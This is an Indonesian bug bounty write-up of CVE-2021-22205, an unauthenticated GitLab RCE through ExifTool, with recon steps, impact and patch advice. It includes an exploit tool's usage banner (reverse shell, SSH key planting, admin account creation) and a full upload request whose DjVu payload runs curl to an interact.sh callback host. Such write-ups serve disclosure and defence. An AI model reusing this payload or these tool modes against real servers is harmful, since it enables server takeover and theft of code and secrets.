---
title: '[BUG BOUNTY] GitLab CE/EE Remote Code Execution'
date: '2021-11-17T09:35:19+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /bug-bounty-gitlab-ce-ee-remote-code-excecution/
author: Danang Avan Maulana
categories:
- Bug Bounty
tags: []
description: Write-up bug bounty CVE-2021-22205, RCE tanpa autentikasi di GitLab CE/EE lewat ExifTool saat upload gambar, mulai dari recon, deteksi, dampak, sampai perbaikannya.
wp_id: 3721
cover:
  image: gitlab-bug-bounty.jpg
  alt: '[BUG BOUNTY] Gitlab CE/EE Remote Code Excecution'
  relative: true
authors:
- dalpan
---

Pada 7 April 2021, peneliti bernama vakzz melaporkan lewat HackerOne bahwa ia menemukan kerentanan *Remote Code Execution* (RCE) saat pengguna mengunggah gambar ke GitLab. Saat itu, GitLab Workhorse meneruskan file gambar ke ExifTool untuk membuang metadata yang tidak ada di daftar tag yang diizinkan. Masalahnya, ExifTool memproses file DjVu dengan cara yang memungkinkan kode Perl di dalam metadata ikut dieksekusi.

Kerentanan ini diberi nomor [CVE-2021-22205](https://nvd.nist.gov/vuln/detail/CVE-2021-22205). Awalnya dinilai hanya bisa dieksploitasi oleh pengguna yang sudah login, lalu skornya dinaikkan menjadi 10.0 (CVSS 3.1) setelah diketahui bisa dieksploitasi **tanpa autentikasi**. Penyerang dapat menjalankan perintah apa pun di server sebagai user sistem `git`, yaitu akun yang menjalankan layanan GitLab dan punya akses ke seluruh repositori.

Itulah gambaran singkat celah yang saya temukan saat bug bounty hunting di beberapa website. Penjelasan lengkapnya bisa dibaca di [blog Rapid7](https://www.rapid7.com/blog/post/2021/11/01/gitlab-unauthenticated-remote-code-execution-cve-2021-22205-exploited-in-the-wild/).

Berikut cara saya menemukan kerentanan ini pada sebuah aplikasi, sampai laporannya dinyatakan valid dan mendapat bounty.

### **Summary**

**GitLab** adalah platform untuk mengelola repositori **Git**, yaitu sistem *version control* yang membantu tim pengembang mengelola perubahan kode sumber. GitLab bisa dipakai sebagai layanan online maupun dipasang di server sendiri (*self-hosted*), dalam edisi Community (CE) dan Enterprise (EE).

**Remote Code Execution** adalah kerentanan yang memungkinkan penyerang menjalankan perintah atau kode di server target dari jarak jauh. RCE termasuk kategori paling berbahaya, karena biasanya berujung pada pengambilalihan server.

### Proof of concept

Seperti bug hunter pada umumnya, tahap pertama adalah *reconnaissance* (pengumpulan informasi). Di tahap ini saya mencari subdomain target yang menjalankan GitLab.

*One-liner* pencarian subdomain:

```
van@tegalsec:~$ curl https://subbuster.cyberxplore.com/api/find?domain=redacted.com -s | grep -Po "(([\w.-]*)\.([\w]*)\.([A-z]))\w+"
```

Atau dengan Google dorking:

![](Screenshot-2021-11-16-at-15-32-41-inurl-users-sign_in-gitlab-Penelusuran-Google.png)

*Perlu diingat, tidak semua instance GitLab rentan. Hanya versi tertentu yang belum diperbarui.*

Untuk menguji kerentanan ini, saya memakai tool otomatis <https://github.com/inspiringz/CVE-2021-22205>. Untuk bug bounty, cukup gunakan mode `detect` atau RCE yang hanya mengirim hasil perintah sederhana seperti `id` atau `whoami`. Jangan memakai mode yang membuat akun, mengubah password, atau memasang SSH key di sistem target.

#### Menguji GitLab CE/EE Remote Code Execution

```
🐚 ››› python CVE-2021-22205.py

░░░░▐▐░░░ CVE-2021-22205
▐ ░░░░░▄██▄▄ GitLab CE/EE Unauthenticated RCE using ExifTool
▀▀██████▀░░ Affecting all versions starting from 11.9
░░▐▐░░▐▐░░ security.humanativaspa.it/gitlab-ce-cve-2021-22205-in-the-wild
▒▒▒▐▐▒▒▐▐▒ github.com/inspiringz/CVE-2021-22205

Usage:
python3 CVE-2021-22205.py -u site_url -m detect # gitlab version & vuln detect
python3 CVE-2021-22205.py -u site_url -m rce1 'id' # rce (echo via postbin oob)
python3 CVE-2021-22205.py -u site_url -m rce2 'id' # rce (echo via write file) *
python3 CVE-2021-22205.py -u site_url -m rev ip port # reverse bash shell
python3 CVE-2021-22205.py -u site_url -m ssh git/root # append ssh authorized_keys
python3 CVE-2021-22205.py -u site_url -m add user pass # add manager account *
python3 CVE-2021-22205.py -u site_url -m mod user # modify specified user's password => P4ss@GitLab
python3 CVE-2021-22205.py -u site_url -m rec user # restore specified user's original password
```

#### Mendeteksi versi dan kerentanan

![](IMG_20211116_145859.jpg)

#### RCE (hasil dikirim lewat PostBin/OOB)

![](IMG_20211116_150523.jpg)

#### Dampak

Penyerang bisa menjalankan perintah apa pun di server GitLab, membaca seluruh kode sumber dan rahasia (token, kredensial) di repositori, membuka *reverse shell*, hingga mengambil alih server sepenuhnya. Kerentanan ini juga terbukti dieksploitasi secara massal di internet.

#### Rekomendasi perbaikan

GitLab merilis perbaikan di versi 13.10.3, 13.9.6, dan 13.8.8. Perbarui GitLab ke versi tersebut atau yang lebih baru, dan sebaiknya ke versi terbaru yang masih didukung.

Karena kerentanan ini bisa dieksploitasi tanpa login, instance GitLab yang terbuka langsung ke internet paling berisiko. Jika memungkinkan, letakkan GitLab di belakang VPN atau batasi aksesnya hanya dari jaringan internal. Setelah memperbarui, periksa juga tanda-tanda kompromi, seperti akun admin baru yang tidak dikenal.

#### Contoh aplikasi yang sudah diperbaiki

Request:

```
POST /uploads/user HTTP/1.1
Host: gitlab.redacted.com
User-Agent: Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2225.0 Safari/537.36
Connection: close
Content-Length: 923
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryIMv3mxRg59TkFSX5
Cookie: experimentation_subject_id=[REDACTED]; _gitlab_session=[REDACTED]
X-CSRF-Token: [REDACTED]
Accept-Encoding: gzip


------WebKitFormBoundaryIMv3mxRg59TkFSX5
Content-Disposition: form-data; name="file"; filename="test.jpg"
Content-Type: image/jpeg

AT&TFORM DJVMDIRM. F޿ !ȑN ڈkD ,q In"?FORM^DJVUINFO
d INCL shared_anno.iffBG44 J7 *BG44 BG44
FORM DJVIANTa P(metadata
(Copyright "\
" . qx{curl `uname`.c6a9ihdrodis621a0qqgcgkj11yyyyyyr.interact.sh?bugbounty=`whoami`} . \
" b ") )
```

Response:

```
Dumped HTTP response for https://gitlab.redacted.com/uploads/user
HTTP/1.1 404 Not Found
Connection: close
Transfer-Encoding: chunked
Alt-Svc: clear
Cache-Control: no-cache
Content-Type: text/html; charset=utf-8
Date: Wed, 17 Nov 2021 05:55:23 GMT
Referrer-Policy: strict-origin-when-cross-origin
Server: nginx
Vary: Accept-Encoding
Via: 1.1 google, 1.1 google
X-Content-Type-Options: nosniff
X-Download-Options: noopen
X-Frame-Options: DENY
X-Gitlab-Custom-Error: 1
X-Permitted-Cross-Domain-Policies: none
X-Request-Id: Mzqmz755mF2
X-Runtime: 0.014970
X-Ua-Compatible: IE=edge
X-Xss-Protection: 1; mode=block
```

![](IMG_20211117_232234.jpg)

Pada versi yang sudah diperbaiki, request upload tanpa autentikasi seperti di atas ditolak dengan respons HTTP 404, sehingga payload tidak lagi diproses ExifTool.

Referensi:

<https://hackerone.com/reports/1154542>

<https://www.rapid7.com/blog/post/2021/11/01/gitlab-unauthenticated-remote-code-execution-cve-2021-22205-exploited-in-the-wild/>

<https://www.thesecmaster.com/how-to-fix-cve-2021-22205-unauthenticated-rce-vulnerability-in-gitlab/>
